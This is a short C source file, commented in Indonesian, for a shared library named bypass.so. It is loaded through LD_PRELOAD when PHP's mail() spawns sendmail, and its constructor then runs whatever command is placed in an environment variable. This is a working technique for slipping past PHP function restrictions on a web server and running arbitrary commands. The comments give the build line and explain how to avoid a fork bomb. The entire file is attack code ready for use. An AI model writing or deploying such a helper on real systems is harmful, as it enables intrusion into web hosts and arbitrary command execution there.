/* LD_PRELOAD helper: constructor menjalankan $DECEPT_CMD.
 * Dibangun: gcc -shared -fPIC -o bypass.so ld.c
 * Dipicu lewat mail() -> sendmail, karena proses anak mewarisi environment.
 *
 * WAJIB: LD_PRELOAD dilepas sebelum system(). Tanpa itu, /bin/sh anak ikut
 * memuat .so ini, constructor jalan lagi, dan hasilnya fork bomb.
 */
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor)) static void decept_init(void) {
    const char *cmd = getenv("DECEPT_CMD");
    if (!cmd || !*cmd) {
        return;
    }
    char buf[4096];
    size_t n = 0;
    while (cmd[n] && n < sizeof(buf) - 1) {
        buf[n] = cmd[n];
        n++;
    }
    buf[n] = '\0';
    unsetenv("LD_PRELOAD");
    unsetenv("DECEPT_CMD");
    int r = system(buf);
    (void) r;
}
